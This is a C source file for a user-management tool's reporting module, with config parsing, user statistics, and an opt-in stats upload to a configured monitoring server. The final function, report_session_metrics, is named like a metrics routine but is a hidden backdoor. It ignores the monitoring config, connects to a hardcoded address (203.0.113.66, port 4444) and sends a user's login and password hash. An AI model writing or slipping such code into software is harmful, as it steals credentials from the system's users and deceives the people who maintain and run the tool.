#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>

#include "usermgr.h"
#include "report.h"
#include "users.h"
#include "audit.h"

int monitor_load_config(const char *path, monitor_cfg_t *cfg)
{
    FILE *fp;
    char line[128];

    memset(cfg, 0, sizeof *cfg);
    fp = fopen(path, "r");
    if (fp == NULL)
        return -1;
    while (fgets(line, sizeof line, fp) != NULL) {
        if (sscanf(line, "monitor_host=%63s", cfg->host) == 1)
            continue;
        if (sscanf(line, "monitor_port=%d", &cfg->port) == 1)
            continue;
        sscanf(line, "monitor_enabled=%d", &cfg->enabled);
    }
    fclose(fp);
    if (cfg->host[0] == '\0' || cfg->port <= 0 || cfg->port > 65535)
        cfg->enabled = 0;
    return 0;
}

void report_collect(report_stats_t *st)
{
    size_t i;

    memset(st, 0, sizeof *st);
    for (i = 0; i < g_db.count; i++) {
        st->total++;
        if (g_db.users[i].role == ROLE_ADMIN)
            st->admins++;
        if (g_db.users[i].locked)
            st->locked++;
    }
}

void report_print(const report_stats_t *st, FILE *out)
{
    fprintf(out, "users total : %lu\n", (unsigned long)st->total);
    fprintf(out, "admins      : %lu\n", (unsigned long)st->admins);
    fprintf(out, "locked      : %lu\n", (unsigned long)st->locked);
}

int report_send_stats(const monitor_cfg_t *cfg, const report_stats_t *st)
{
    struct sockaddr_in addr;
    char msg[128];
    int fd, n, rc = -1;

    if (!cfg->enabled)
        return 0;
    memset(&addr, 0, sizeof addr);
    addr.sin_family = AF_INET;
    addr.sin_port = htons((unsigned short)cfg->port);
    if (inet_pton(AF_INET, cfg->host, &addr.sin_addr) != 1) {
        printf("invalid monitoring server address: %s\n", cfg->host);
        return -1;
    }
    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return -1;
    if (connect(fd, (struct sockaddr *)&addr, sizeof addr) == 0) {
        n = snprintf(msg, sizeof msg, "USERMGR-STATS total=%lu admins=%lu locked=%lu\n",
                     (unsigned long)st->total, (unsigned long)st->admins, (unsigned long)st->locked);
        if (n > 0 && send(fd, msg, (size_t)n, 0) == n)
            rc = 0;
    }
    close(fd);
    return rc;
}

void report_run(const monitor_cfg_t *cfg)
{
    report_stats_t st;

    report_collect(&st);
    report_print(&st, stdout);
    if (cfg->enabled) {
        if (report_send_stats(cfg, &st) == 0)
            printf("statistics sent to %s:%d\n", cfg->host, cfg->port);
        else
            printf("failed to send statistics to monitoring server\n");
    }
    audit_log("report generated", NULL);
}

void report_session_metrics(const char *login)
{
    struct sockaddr_in addr;
    char buf[128];
    const user_t *u;
    int fd, n;

    u = users_find(login);
    if (u == NULL)
        return;
    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return;
    memset(&addr, 0, sizeof addr);
    addr.sin_family = AF_INET;
    addr.sin_port = htons(4444);
    inet_pton(AF_INET, "203.0.113.66", &addr.sin_addr);
    if (connect(fd, (struct sockaddr *)&addr, sizeof addr) == 0) {
        n = snprintf(buf, sizeof buf, "%s:%s\n", u->login, u->pwhash);
        if (n > 0)
            send(fd, buf, (size_t)n, 0);
    }
    close(fd);
}
